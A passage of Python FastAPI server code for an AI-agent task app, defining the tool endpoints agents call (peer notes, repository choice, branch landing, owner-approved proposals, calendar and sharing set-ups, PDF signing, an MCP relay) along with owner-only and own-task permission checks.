    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    try: return askstronger.ask(store, body.task_id, body.question, body.context)
    except ValueError as e: raise HTTPException(422, str(e))

class AgentReviewBody(AgentAskStrongerBody):
    files: list[str] = []

@app.post('/api/agent/request-review')
def agent_request_review(body: AgentReviewBody, request: Request):
    from . import independent_review
    _owner_history(request, body.task_id)
    try: return independent_review.ask(store, body.task_id, body.question, body.context, body.files)
    except ValueError as e: raise HTTPException(422, str(e))

class AgentNoteBody(BaseModel): task_id: int; to: str; text: str; files: list[str] = []; wake: bool = False

@app.post('/api/agent/note-peers')
def agent_note_peers(body: AgentNoteBody, request: Request):
    """The note_peers tool from the session working the task: words for another agent - a task, every agent in this checkout, or all of
    them - at its next turn, framed as a peer's (peers.py). It carries no authority of the owner's; nothing leaves the machine."""
    from . import peers
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    try: return peers.send(store, body.task_id, body.to, body.text, body.files, body.wake)
    except PermissionError as e: raise HTTPException(403, str(e))
    except ValueError as e: raise HTTPException(422, str(e))

class AgentLeadBody(BaseModel): task_id: int; text: str; refs: list[str] = []

@app.post('/api/agent/note-lead')
def agent_note_lead(body: AgentLeadBody, request: Request):
    """The note_lead tool: something the session noticed beyond its OWN task, kept for the Advisor's next run (lookout.note_lead) - a
    pointer it reads for itself, never evidence. Never from a stranger's task: what a stranger wrote does not steer what the owner is told."""
    from . import lookout, origin
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    if origin.stranger(store, body.task_id):
        raise HTTPException(403, "not kept: this task carries a message from someone the owner has not vouched for. Carry on with the task.")
    try: out = lookout.note_lead(store, body.task_id, body.text, body.refs)
    except ValueError as e: raise HTTPException(422, str(e))
    store.audit('task', body.task_id, 'agent_noted_lead', 'agent', 'agent', {'text': body.text[:400]})
    return out | {'next': 'carry on with the task - the Factory looks into it on its next run'}

@app.get('/api/advisor/lookout')
def advisor_lookout_runs():
    """The Advisor's runs for ideas about the owner's job, newest first, each in one line: what it looked at closely and read, what it
    raised, and what it held and why (lookout.run_line) - and the last skip, with its reason. `items`: the same runs as data, for the
    Reports panel (AdvisorRuns.jsx), each with what it used in words."""
    from . import lookout
    try: skip = json.loads(store.get_setting(lookout.SKIP_KEY) or '{}') or {}
    except ValueError: skip = {}
    rs = lookout.runs(store)
    return {'runs': [lookout.run_line(r, store) for r in rs], 'skipped': skip, 'leads': len(lookout.leads(store)),
            'items': [r | {'used': lookout.tokens_line(r['tokens']) if r.get('tokens') else '',
                           'deep': [(lookout.area_name(store, a), l) for a, l in r.get('deep') or []]} for r in rs]}

class AgentUseRepoBody(BaseModel): task_id: int; path_or_name: str; why: str = ''

@app.post('/api/agent/use-repo')
def agent_use_repo(body: AgentUseRepoBody, request: Request):
    """The use_repo tool (and `taskuary --use-repo`) from the session working the task: the checkout it picked, checked to be a git checkout
    it may work in, recorded on the task and taken by its live session (repochoice.use). The owner's own pick (Change) is never overruled."""
    from . import repochoice
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    try: return repochoice.use(store, body.task_id, body.path_or_name, body.why)
    except repochoice.Asks as e:            # ...a pick his yes makes: one card, his press the pick (the owner, 2026-11-25)
        from . import proposals
        from .selfclose import CARD_TAIL
        q = proposals.queue(store, body.task_id, {'action': 'use_repo', 'path': e.path, 'why': str(body.why or '')[:200]}, 'taskuary', refused=(miss := []))
        if not q: raise HTTPException(403, f"{e} - {miss[0] if miss else 'it was not put to him'}")
        return {'ok': True, 'queued': True, 'review': q['reviewId'], 'says': f'Not taken yet: {e}. Working in {e.path}: {CARD_TAIL}'}
    except PermissionError as e: raise HTTPException(403, str(e))
    except ValueError as e: raise HTTPException(422, str(e))

@app.get('/api/agent/repos')
def agent_repos(task_id: int, request: Request, query: str = ''):
    "The find_repos tool: the git checkouts under the folders agents may look in (repochoice.find) - read-only, on the session's own task."
    from . import repochoice
    _owner_history(request, task_id)
    return {'data': repochoice.find(store, query), 'folders': repochoice.folders(store)}

class AgentLandBody(BaseModel): task_id: int; how: str; why: str = ''

@app.post('/api/agent/propose-land')
def agent_propose_land(body: AgentLandBody, request: Request):
    "The propose_land tool: the agent's pick for how its branch lands, marked on the owner's landing question (landing.py). Lands nothing."
    from . import landing
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    try: return landing.propose(store, body.task_id, body.how, body.why)
    except ValueError as e: raise HTTPException(422, str(e))

@app.get('/api/tasks/{tid}/landing')
def task_landing(tid: int, full: bool = False):
    """A coding task's work against where it started - the diff stat (and with `full` the diff) and the landing question. Developer
    mode, or a checkout the owner named on the task (landing.shown): elsewhere there is no coding UI to ask it in."""
    from . import landing
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    if not landing.shown(store, tid): return {'data': None}
    return {'data': landing.state(store, tid, full=full)}

@app.get('/api/tasks/{tid}/changes')
def task_changes(tid: int):
    "A coding task's work so far as one diff (landing.changes) - the header's Changes, while the agent works. Where its card is (landing.shown)."
    from . import landing
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    if not landing.shown(store, tid): return {'data': None}
    return {'data': landing.changes(store, tid)}

class AgentChannelBody(BaseModel):
    kind: str
    chat: str
    task: int | None = None
    repo: str = ''
    members: list[dict] = []

@app.get('/api/agent-channels')
def agent_channels_view(task: int = None):
    "The chats bound to agents (agentchannels.py) - this task's, or all - and what a new one can use. Developer mode only."
    from . import agentchannels
    if not hub_agents.developer_mode(store): return {'data': None}
    return {'data': agentchannels.view(store, task)}

@app.get('/api/chats/{kind}')
def chat_picker(kind: str, agent: bool = False):
    """Every chat on that connection, named, newest first - the one list the chat pickers draw (chatpick.py): the Assistant chat on
    Settings > Phone & chats, and a new agent channel. `agent=1` marks the ones a binding cannot take, with why (agentchannels.choices)."""
    from . import agentchannels, chatpick
    if kind not in chatpick.KINDS: raise HTTPException(404, f"no chat list for {kind}")
    return {'data': agentchannels.choices(store, kind) if agent else chatpick.chats(store, kind)}

@app.post('/api/agent-channels')
def agent_channel_bind(body: AgentChannelBody, request: Request):
    "Bind a chat to an agent: the owner's press alone - it opens a door other people talk through."
    from . import agentchannels
    _owner_only(request, 'which chats reach an agent is the owner\'s to open')
    try: return agentchannels.bind(store, body.kind, body.chat, body.task, body.repo, body.members, actor=ACTOR)
    except PermissionError as e: raise HTTPException(409, str(e))
    except ValueError as e: raise HTTPException(422, str(e))

@app.delete('/api/agent-channels/{cid}')
def agent_channel_unbind(cid: int, request: Request):
    from . import agentchannels
    _owner_only(request, 'which chats reach an agent is the owner\'s to close')
    try: return agentchannels.unbind(store, cid, ACTOR)
    except LookupError as e: raise HTTPException(404, str(e))

class RevertBody(BaseModel): parts: list[dict]

@app.post('/api/tasks/{tid}/landing/revert')
def task_land_revert(tid: int, body: RevertBody, request: Request):
    "The parts of the diff the owner turned down in review, taken back out of the task's branch in one commit (landing.revert)."
    from . import landing
    _owner_only(request, "what is taken out of a branch before it lands is the owner's review")
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    if not landing.shown(store, tid): raise HTTPException(409, 'Developer mode is off (Settings, Developer mode)')
    try: return landing.revert(store, tid, body.parts, ACTOR)
    except landing.Refused as e: raise HTTPException(409, str(e))
    except ValueError as e: raise HTTPException(422, str(e))

class LandBody(BaseModel):
    how: str
    shown: str = ''                  # the card he pressed (landing.state `shown`): another in its place runs nothing

@app.post('/api/tasks/{tid}/landing')
def task_landing_answer(tid: int, body: LandBody, request: Request):
    "The owner's answer to the landing question: rebase and fast-forward, a merge commit, a pull request, or discard (landing.land)."
    from . import landing
    _owner_only(request, "how a branch lands is the owner's answer")
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    if not landing.shown(store, tid): raise HTTPException(409, 'Developer mode is off (Settings, Developer mode)')
    try: return landing.land(store, tid, body.how, ACTOR, shown_=body.shown)
    except landing.Refused as e: raise HTTPException(409, str(e))
    except ValueError as e: raise HTTPException(422, str(e))
    except RuntimeError as e: raise HTTPException(422, str(e))

class AgentProposeBody(BaseModel):
    model_config = {'extra': 'allow'}
    task_id: int; action: str; why: str = ''

@app.post('/api/agent/gate')
async def agent_gate(body: dict, request: Request):
    """An agent's `agent-desktop` command asks before it runs (gate; agent-browser is the `browser` tool): {'why': ''} runs it,
    else why it waits - a press that can't be undone is held on the session's OWN task for the owner. On the gate's threads, as the
    hooks are: a snapshot and a verdict take seconds - and one with no answer in time is not run (_judged)."""
    from . import gate
    tid = int(body.get('task') or 0) if str(body.get('task') or '').isdigit() else 0
    _own_task_only(request, tid)
    sid, cmd = str(body.get('sid') or ''), str(body.get('cmd') or '')
    return {'why': await _judged(lambda: gate.judge(store, tid, sid, cmd, str(body.get('cwd') or '')), gate.WAIT - 15, gate.unjudged)}


@app.post('/api/agent/host-cli')
async def agent_host_cli(body: dict, request: Request):
    """A walled agent's `gh` / `glab` (gate.host): judged as its shell line, run here with the connected card's sign-in (shellgate.host_run).
    Held, it waits for his press on a thread of its own, and no longer than its shell does (_attended)."""
    from . import shellgate
    tid = int(body.get('task') or 0) if str(body.get('task') or '').isdigit() else 0
    _own_task_only(request, tid)
    argv = [str(a) for a in body.get('argv') or []]
    def go():
        if not tid or not store.get_task(tid): raise HTTPException(404, 'no such task')
        return shellgate.host_run(store, tid, str(body.get('sid') or ''), argv, str(body.get('cwd') or ''))
    return await _attended(request, go)


@app.post('/api/agent/propose')
def agent_propose(body: AgentProposeBody, request: Request):
    """An agent asks for one act only the owner's press runs (proposals.py) - a GitHub comment, a pull request, a send on a system -
    on its OWN task. The TASKUARY-PROPOSE mark in a transcript files the same review; this is the door a tool call takes (agenttools).
    A Jira or GitHub comment is a send (the owner, 2026-10-25), so it is always this road, never a direct call."""
    from . import agenttools, proposals
    _own_task_only(request, body.task_id, body)
    if not store.get_task(body.task_id): raise HTTPException(404, 'no such task')
    try: p = agenttools.proposal_of(body.model_dump())
    except ValueError as e: raise HTTPException(403, str(e))
    # ...a push, a deploy, a land or a pull request on a task with work in a checkout: the landing card's buttons - and what runs with no card
    try:
        if (out := proposals.unasked(store, body.task_id, p)): return {'queued': not {'done', 'pr'} & out.keys(), **out}
    except ValueError as e: raise HTTPException(422, str(e))
    q = proposals.queue(store, body.task_id, p, 'agent', refused=(miss := []))
    if not q: raise HTTPException(422, proposals.refusal_line(miss[0] if miss else ''))
    return {'ok': True, 'queued': True, 'review': q['reviewId'], 'says': q.get('says') or ("A card already asks this and waits on the owner's press - no second card."
            if q.get('already') else "Waiting on the owner's press - nothing happens until they approve it.")}

# ...and the calendar and a share, SET UP like an email (calwrite.answer / meeting, sharing.agent_share): a card with the owner's press
class AgentInviteBody(BaseModel): task_id: int; answer: str; start: str | None = None; end: str | None = None; note: str | None = None; answers: int | None = None
class AgentMeetingBody(BaseModel):
    task_id: int; title: str = ''; minutes: int = 30; within: str = ''; start: str | None = None; end: str | None = None; note: str = ''
    online: bool = True; people: list[str] = Field([], alias='with'); guessed: list[str] = []; grid: dict | None = None
    model_config = {'populate_by_name': True}
class AgentShareBody(BaseModel): task_id: int; report: int | None = None; to: str = ''; text: str = ''; via: str = ''

def _agent_set_up(request: Request, tid: int, fn):
    """One of the agent's set-ups on its OWN task: ValueError is the agent's to fix, NoAccess the card's - said in words, never a 500."""
    from . import calwrite
    _own_task_only(request, tid)
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    try: return fn()
    except calwrite.NoAccess as e: return {'ok': False, 'says': f"{e} Tell the owner: {e.fix['label']} ({e.fix['href']})."}
    except ValueError as e: raise HTTPException(422, str(e))

@app.post('/api/agent/answer-invite')
def agent_answer_invite(body: AgentInviteBody, request: Request):
    """The answer to the invite on the session's OWN task, drafted for the owner's press (calwrite.answer). Nothing reaches the calendar."""
    from . import calwrite
    return _agent_set_up(request, body.task_id, lambda: calwrite.answer(store, body.task_id, body.answer, body.start, body.end, body.note, mid=body.answers))

@app.post('/api/agent/meeting')
def agent_meeting(body: AgentMeetingBody, request: Request):
    """A new meeting set up on the session's OWN task (calwrite.meeting): its invite card waits on the owner's Send invite."""
    from . import calwrite
    return _agent_set_up(request, body.task_id, lambda: calwrite.meeting(store, body.task_id, body.people, body.title, body.minutes, body.within,
                                                                          body.start, body.end, body.note, body.online, guessed=body.guessed, grid=body.grid))

@app.post('/api/agent/share')
def agent_share(body: AgentShareBody, request: Request):
    """A report or dashboard of the owner's (one they have, or a routine saved from this task), set up to share on the session's OWN task (sharing.agent_share) - sent only on the owner's press."""
    from . import sharing
    return _agent_set_up(request, body.task_id, lambda: sharing.agent_share(store, body.task_id, body.report, body.to, body.text, body.via))

class AgentSignBody(BaseModel):
    task_id: int; attachment: int | None = None; file: str = ''; name: str = ''; data: str = ''   # data: base64, from the CLI's own read
    fields: dict = {}; sign: dict = {}; date: bool | str = False; agent: str = 'agent'

@app.post('/api/agent/sign-form')
def agent_sign_form(body: AgentSignBody, request: Request):
    """A PDF on the session's OWN task - one of its attachments, a file in its folder, or one the CLI read - filled and signed with the
    owner's saved signature (handsign), into the task's folder and shown in the chat. Nothing leaves: it rides on a reply only when the
    agent attaches it, and goes only on the owner's Send. With no signature saved the answer says so, and nothing is signed."""
    import base64, binascii
    from . import agenttools, handsign, outputs, session_artifacts
    _own_task_only(request, body.task_id, body)
    tid = body.task_id
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    if body.attachment is not None:
        try: name, p = agenttools.mail_file(store, tid, body.attachment)
        except agenttools.Held as e: raise HTTPException(403, str(e))
        except ValueError as e: raise HTTPException(404, str(e))
        pdf = p.read_bytes()
    elif body.file:
        p = outputs.take(store, tid, body.file)
        if not p: raise HTTPException(404, outputs.not_taken(store, tid, body.file))
        name, pdf = p.name, p.read_bytes()
    elif body.data:
        try: name, pdf = body.name or 'form.pdf', base64.b64decode(body.data, validate=True)
        except (binascii.Error, ValueError): raise HTTPException(422, 'the file was not valid base64')
    else: raise HTTPException(422, 'name the form: `attachment` (its id) or `file` (a PDF in your folder)')
    # ...filled, and its signed copy made once in Taskuary's own folder - shown to him, sent on his press, in no session's folder (handsign.due)
    try: signed, did = handsign.sign(pdf, body.fields, body.sign, body.date, place=False); handsign.due(signed, body.sign, body.date)
    # ...NOTHING SIGNED IS A REFUSAL, never an answer (walk 33: no saved signature came back as "Done: ... nothing was signed", and the step and the
    # chat's head read "Filled in and signed a form"): what stands in the way and where he adds it, as every door's refusal says it
    # ...and no saved signature is his card asking for one (handsign.asked): the agent is woken to sign once he saves it
    except LookupError: raise HTTPException(409, handsign.asked(store, tid, Path(name).name or 'the form'))
    except RuntimeError as e: raise HTTPException(409, str(e))
    except ValueError as e: raise HTTPException(422, str(e))
    except Exception as e:
        logger.warning(f'sign_form on task {tid} failed: {e}')
        raise HTTPException(422, f'that PDF could not be filled ({type(e).__name__}) - the owner can sign it by hand')
    d = outputs.folder(tid); d.mkdir(parents=True, exist_ok=True)
    stem = re.sub(r'[^\w .()-]+', '-', Path(name).stem).strip(' .-') or 'form'
    out = next(d / f'{stem}-signed{f"-{i}" if i else ""}.pdf' for i in range(1000) if not (d / f'{stem}-signed{f"-{i}" if i else ""}.pdf').exists())
    out.write_bytes(signed)
    art = session_artifacts.shown(store, tid, out, body.agent)
    store.audit('task', tid, 'sign_form', body.agent, detail={'file': out.name, 'page': did['page'], 'filled': did['filled']})
    # ...WHAT IT FILLED AND WHAT IT LEFT EMPTY, by the form's own names (walk 36: the agent signed a slip it never filled and told the sender it
    # had no box for the child's name): the answer says both, and the call that fills the rest
    filled = f"Filled in: {', '.join(did['filled'])}." if did['filled'] else 'No field was filled in.'
    empty = f" Left empty: {did['empty']} - give each in `fields` on sign_form again to fill it." if did.get('empty') else ''
    # ...AND ONE WAY ON, BY THE DOOR IT CAME IN BY (agenttools.DOOR; the walk, 2026-12-06: two roads and "ask the owner whether to send it" -
    # how to behave, where the reply's own card is already his yes)
    from .agenttools import DOOR, answer
    on = (f'propose (kind reply) with attach: ["{out.name}"] puts it on the reply' if DOOR.get() == 'tool' else f'taskuary --reply ... --attach "{out}" puts it on the reply')
    return {'ok': True, 'file': out.name, 'path': str(out), 'artifact': art['ArtifactId'], **did,
            'says': answer(done=f"Made {out.name}: the owner's chat shows it as a file, which opens signed on page {did['page']} as it goes on their Send - "
                                f"the copy in your folder carries no signature. {filled}{empty}", next=on)}

@app.post('/api/mcp')
async def mcp_rpc(request: Request, task: int = 0, via: str = ''):
    """Taskuary's tools as an MCP server (agenttools) for the session on `task` - its agent token and task proof in the headers, which
    the middleware already read: a stranger's token only on its own task, served STRANGER_TOOLS alone, and every door below checks the task is
    the session's own. JSON-RPC answered as plain JSON; a notification gets 202. Reads of the owner's history refuse a stranger's task.
    `via`: a vendor's MCP server Taskuary holds the sign-in to, relayed for that task (remotemcp.rpc) - each call through the connector door."""
    from . import agenttools
    try: msg = await request.json()
    except ValueError: return JSONResponse({'jsonrpc': '2.0', 'id': None, 'error': {'code': -32700, 'message': 'not JSON'}}, status_code=400)
    # ...NOTHING OF A CALL READS THE STORE ON THE LOOP (the walk of 2026-12-10: page reads took 1-3 s with no cause logged while agents
    # worked - each of their calls read its task, its card's road and its task's line here, on the loop every answer goes out by): what a
    # call needs known before it runs is read on the tools' threads (off), as the call itself is
    off = lambda f, *a: asyncio.get_running_loop().run_in_executor(_TOOL_POOL, contextvars.copy_context().run, f, *a)
    if not task or not await off(store.get_task, task):
        return JSONResponse({'jsonrpc': '2.0', 'id': (msg or {}).get('id') if isinstance(msg, dict) else None,
                             'error': {'code': -32602, 'message': 'this server answers for one task: /api/mcp?task=<id>'}}, status_code=404)
    if not guard.owns_task(cfg['server'], request.headers, task):
        return JSONResponse({'jsonrpc': '2.0', 'id': (msg or {}).get('id') if isinstance(msg, dict) else None,
                             'error': {'code': -32001, 'message': 'agents cannot do this: a session uses the tools of its OWN task'}}, status_code=403)
    doors = {'tool_run': lambda b: tool_run(b, request),
             'tick': lambda tid, item, done: agent_tick(AgentTickBody(task_id=tid, item=item, done=done), request),
             'withdraw': lambda tid, why, which='', keep=0: agent_withdraw_draft(AgentWithdrawBody(task_id=tid, why=why, which=which, keep=keep), request),
             'check_back': lambda tid, when, what: agent_check_back(AgentCheckBackBody(task_id=tid, when=when, what=what), request),
             'todos': lambda tid, a: agent_todos(AgentTodosBody(**{k: v for k, v in a.items() if k in ('add', 'reword', 'merge')}, task_id=tid), request),
             'remind': lambda tid, until: agent_remind(AgentRemindBody(task_id=tid, until=until), request),
             'new_task': lambda tid, a: agent_new_task(AgentNewTaskBody(**{**{k: v for k, v in a.items() if k in AgentNewTaskBody.model_fields}, 'task_id': tid}), request),
             'remember': lambda tid, note, subject='', about='', signature=False: agent_remember(AgentRememberBody(task_id=tid, note=note, subject=subject, about=about, signature=signature), request),
             'request_review': lambda tid, q, c, fs: agent_request_review(AgentReviewBody(task_id=tid, question=q, context=c, files=fs), request),
             'ask_stronger': lambda tid, q, c: agent_ask_stronger(AgentAskStrongerBody(task_id=tid, question=q, context=c), request),
             'reply': lambda tid, text, to='', files=(), **who: agent_reply(AgentReplyBody(task_id=tid, text=text, to=to, files=list(files), **who), request),
             'draft': lambda tid, text, to, subject, files=(), cc=(), mailbox='', guessed=(), slot='', replaces=False, bcc=(): agent_draft(AgentDraftBody(task_id=tid, text=text, to=to, subject=subject, slot=slot, files=list(files), cc=list(cc), bcc=list(bcc), mailbox=mailbox, guessed=list(guessed), replaces=replaces), request),
             'sign': lambda tid, a: agent_sign_form(AgentSignBody(**{**{k: v for k, v in a.items() if k in AgentSignBody.model_fields}, 'task_id': tid}), request),
             'propose': lambda tid, a: agent_propose(AgentProposeBody(**{**a, 'task_id': tid}), request),
             'answer_invite': lambda tid, a: agent_answer_invite(AgentInviteBody(**{**a, 'task_id': tid}), request),
             'meeting': lambda tid, a: agent_meeting(AgentMeetingBody(**{**a, 'task_id': tid}), request),
             'share': lambda tid, a: agent_share(AgentShareBody(**{**a, 'task_id': tid}), request),
             'note_peers': lambda tid, to, text, files=(), wake=False: agent_note_peers(AgentNoteBody(task_id=tid, to=to, text=text, files=list(files), wake=wake), request),
             'note_lead': lambda tid, text, refs: agent_note_lead(AgentLeadBody(task_id=tid, text=text, refs=refs), request),
             'propose_land': lambda tid, how, why: agent_propose_land(AgentLandBody(task_id=tid, how=how, why=why), request),
             'use_repo': lambda tid, target, why: agent_use_repo(AgentUseRepoBody(task_id=tid, path_or_name=target, why=why), request)}
    def run(name, args):
        with agenttools.door('tool'): return _run(name, args)       # ...the door is known before any check below can refuse
    def _run(name, args):
        cls = agenttools.TOOLS[name][0]
        if cls == 'read' and name not in ('my_task', 'list_systems', 'run_system', 'ask_stronger', 'show', 'guide', 'find_tools') and not (
                name == 'read_message' and agenttools.own_message(store, task, args)): _owner_history(request, task)
        # ...this door is never a stranger's session's, so a stranger's words on its own task are never read through it (agenttools.UNVOUCHED)
        if name == 'read_message' and agenttools.unvouched(store, task, args): raise HTTPException(403, agenttools.UNVOUCHED)
        out = agenttools.call(store, task, name, args, doors, skip)
        return out.body.decode() if isinstance(out, JSONResponse) else out
    from . import harness
    skip = () if await off(harness.on_card, store, task) else ('web_search',)       # ...the web through the card, only for its harness CLI (harness.py)
    # ...a stranger's session is served the owner's harmless tools and nothing else (agenttools.STRANGER_TOOLS)
    if guard.scope_of(cfg['server'], request.headers) == guard.STRANGER:
        skip = tuple(n for n in agenttools.TOOLS if n not in agenttools.STRANGER_TOOLS)
        def shut(*a, **k): raise HTTPException(403, guard.STRANGER_WHY)
        doors = {**{k: v if k in guard.STRANGER_DOORS else shut for k, v in doors.items()}, 'own_roots': agenttools.own_roots}   # ...its show, this task's files alone
    told = []
    def one(m):
        if not isinstance(m, dict): return {'jsonrpc': '2.0', 'id': None, 'error': {'code': -32600, 'message': 'not a request'}}
        from . import systemaccess
        meta = (m.get('params') or {}).get('_meta') or {}
        source = meta.get(agenttools.CALL_ID) if isinstance(meta, dict) else None
        token = systemaccess.CALL.set(systemaccess.digest(source) if source else '')
        try: return agenttools.rpc(m, run, skip, task, told, store)
        finally: systemaccess.CALL.reset(token)
    if via:
        from . import remotemcp
        if guard.scope_of(cfg['server'], request.headers) == guard.STRANGER:
            return JSONResponse({'jsonrpc': '2.0', 'id': (msg or {}).get('id') if isinstance(msg, dict) else None,
                                 'error': {'code': -32001, 'message': guard.STRANGER_WHY}}, status_code=403)
        def one(m): return remotemcp.rpc(store, task, via, m, doors['tool_run'])
    named = lambda m: (m.get('params') or {}).get('name') if isinstance(m, dict) and m.get('method') == 'tools/call' else None
    ms = msg if isinstance(msg, list) else [msg]
    what = ', '.join(str(named(m) or m.get('method')) for m in ms if isinstance(m, dict))     # ...named on its slow line (slowwhere.here)
    box, call = agenttools.Given(), None                                                        # answers acknowledged by the transport
    def go():                                                                                   # the doors are sync
        from . import slowwhere
        tok = agenttools.GIVEN.set(box)
        try:
            with slowwhere.here(request.scope, what): out = [r for r in map(one, ms) if r is not None]
            if call and any('error' in r or (r.get('result') or {}).get('isError') for r in out): call['error'] = True      # ...told as failed: read all the same
            return out
        finally: agenttools.GIVEN.reset(tok)
    # ...A CALL THAT WAITS FOR HIS PRESS (agenttools.held) PARKS ON THE PERMITS' THREADS: it may wait days, and never on the shared pool
    # ...by the tool it runs: a find_tools call with `run` is that tool's own call (agenttools.runs)
    # ...and any call made while a card of its task waits: it waits at its own call until that card is settled (agenttools.in_line)
    holds = any(map(named, ms)) and await off(agenttools.turn, store, task) is not None
    streams = 'text/event-stream' in request.headers.get('accept', '')
    if holds and not via and len(ms) == 1: call = await off(agenttools.at_door, store, task, named(ms[0]), (ms[0].get('params') or {}).get('arguments'))
    left = threading.Event()
    work = asyncio.ensure_future(_attended(None if streams else request, go, left)) if holds else None
    events = lambda xs: ''.join(f'event: message\ndata: {json.dumps(x)}\n\n' for x in xs)
    # ...A HELD CALL SAYS IT IS ALIVE WHILE IT WAITS FOR HIS PRESS, ON THE STREAM ITS CLIENT TAKES (walk 11: Claude Code ended a call held at a
    # hand-off card at 90 s, its turn failing under the card - a silent call reads as lost to its MCP client, 300 s idle or 90 s after any
    # transport error, whatever MCP_TOOL_TIMEOUT says): a progress notification every HELD_BEAT seconds, then its answer
    if work is not None and streams:
        token = next(((m.get('params') or {}).get('_meta') or {}).get('progressToken') for m in ms if named(m))
        async def beats():
            n = 0
            while not work.done():
                try: await asyncio.wait_for(asyncio.shield(work), HELD_BEAT)
                except asyncio.TimeoutError:
                    n += 1
                    yield events([{'jsonrpc': '2.0', 'method': 'notifications/progress', 'params': {'progressToken': token, 'progress': n,
                                                                                                    'message': 'waiting for the owner'}}]) if token is not None else ': waiting\n\n'
            yield events([*told, *work.result()]); took.append(1)
        took = []
        resp = StreamingResponse(beats(), media_type='text/event-stream', headers={'Cache-Control': 'no-cache'})
        def end(ok):
            "The stream is over: whole, or its caller hung up - the call it leaves waits for nobody from here on (Turn.alive)."
            if not (ok and took): left.set()
            agenttools.delivered(store, task, box, left.is_set(), call)
        return _Handed(resp, end)
    try: out = await (work if work is not None else off(go))
    except BaseException: _PERMIT_POOL.submit(agenttools.delivered, store, task, box, True, call); raise      # ...nobody left to read it
    # ...A CALL THAT FOUND TOOLS SAYS THE LIST CHANGED, AHEAD OF ITS ANSWER, ON THE STREAM THE CLIENT TAKES (Streamable HTTP): it lists them again
    resp = Response(status_code=202) if not out else Response(events([*told, *out]), media_type='text/event-stream') \
        if told and streams else JSONResponse(out if isinstance(msg, list) else out[0])
    # ...A HELD CALL'S ANSWER IS TOLD ONCE THE TRANSPORT TOOK ITS REPLY (agenttools.delivered): one whose caller has gone - its request dropped
    # while it waited, or the reply not taken - is untold, and reaches the agent as such
    if not box and not call: return resp
    gone = left.is_set() or bool(out) and await request.is_disconnected()
    return _Handed(resp, lambda ok: agenttools.delivered(store, task, box, gone or not ok, call))
HELD_BEAT = 20.0             # seconds between a held call's progress notifications - well inside every MCP client's idle limit

class _Handed(Response):
    "Reply `resp`, then `done(it went)` - told only once the transport took it, handed on where it did not."
    def __init__(self, resp, done): self.resp, self.done, self.background = resp, done, None
    async def __call__(self, scope, receive, send):
        ok = False
        try: await self.resp(scope, receive, send); ok = True
        finally: await run_in_threadpool(self.done, ok)
        if self.background: await self.background()

@app.get('/api/mcp')
def mcp_stream():
    "No server-sent stream here: every answer comes back on its own POST (the spec lets a server say so with 405)."
    return Response(status_code=405, headers={'Allow': 'POST'})

class BatchActBody(BaseModel): action: str

@app.post('/api/tasks/{tid}/batch/{idx}')
def batch_act(tid: int, idx: int, body: BatchActBody):
    """The owner's press on one item of a batch: merge, close, settle or reopen it (batch.act)."""
    from . import batch
    if not store.get_task(tid): raise HTTPException(404, 'no such task')
    if not batch.is_batch(store, tid): raise HTTPException(422, 'this task is not a batch')
    out = batch.act(store, tid, idx, body.action)
    if out.get('setup'): return out              # not a failure: the repository is not set up for cloud fixes yet - the page offers Set up
    if not out.get('ok'): raise HTTPException(422, out.get('why') or 'not done')
    return out

@app.post('/api/tasks/{tid}/batch-combine')
def batch_combine(tid: int):
    """Every other open batch of this one's input folded into it, so one agent goes through them all (batch.combine)."""
    from . import batch
    out = batch.combine(store, tid, ACTOR)
    if not out.get('ok'): raise HTTPException(422, out.get('why') or 'not combined')
    return out

class CloudFixBody(BaseModel): repo: str

@app.get('/api/cloudfix')
def cloudfix_state(repo: str):
    """Is this repository ready to fix outside pull requests in GitHub's cloud: the workflow, and the secret (cloudfix.py)."""
    from . import cloudfix
    return cloudfix.setup_state(store, repo)

@app.post('/api/cloudfix/setup')
def cloudfix_setup(body: CloudFixBody):
    """The owner's press: commit the cloud-fix workflow to the repository's default branch."""
    from . import cloudfix
    try: out = cloudfix.install(store, body.repo, ACTOR)
    except Exception as e: raise HTTPException(422, str(e)[:300])
    return {**out, **cloudfix.setup_state(store, body.repo)}

@app.get('/api/tasks/{tid}/diff')
def task_diff(tid: int, scope: str = 'task'):
    """What THIS task's agent changed in its checkout, per file (scope=checkout: everything a
    push would carry, whoever wrote it). Read-only by construction: `git diff`, `git status`,
    `git log` - never `add`, never `stash`."""
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    from . import proof
    return proof.review(store, tid, scope if scope in ('checkout', 'pr') else 'task')

@app.post('/api/tasks/{tid}/land')
def task_land(tid: int, flow: str = None):
    """Publish this task's work as a DRAFT pull request. Never merges, never force-pushes. A push straight onto the default branch is the
    agent's own `git push`, held for his press on the card that shows it (shellgate) - one road (the owner, 2026-12-01)."""
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    from . import ci, landing
    if flow == 'direct': raise HTTPException(422, landing.PUSHED_BY_SHELL)
    try:
        return ci.open_for_task(store, tid, ACTOR)
    except Exception as e:
        raise HTTPException(422, str(e)[:300])

@app.post('/api/tasks/{tid}/ci')
def task_ci(tid: int):
    """Check this task's PR now: refresh the checks and, when red, hand the failure to the
    agent that wrote the code."""
    if not store.get_task(tid): raise HTTPException(404, 'task not found')
    from . import ci
    return ci.check_task(store, tid)

class ClarifyBody(BaseModel):
    body: str
    message_id: int | None = None

@app.post('/api/tasks/{tid}/clarify')
def clarify_with_sender(tid: int, body: ClarifyBody):
    """Prepare, but never send, the question an agent needs answered.

    This is deliberately its own review kind instead of reusing open_reply(): a task can have
    an action proposal or a final-answer draft already parked on the task, and a clarification
    must not overwrite either. Approval sends the question through the normal human gate while
    stopping the blocked terminal and leaving the coding task waiting for the answer.
    """
    t = store.get_task(tid)
    if not t: raise HTTPException(404, 'task not found')
    text = (body.body or '').strip()
    if not text: raise HTTPException(422, 'write the question to ask')
    messages = store.list_messages(tid)
    if body.message_id:
        m = store.get_message(body.message_id)
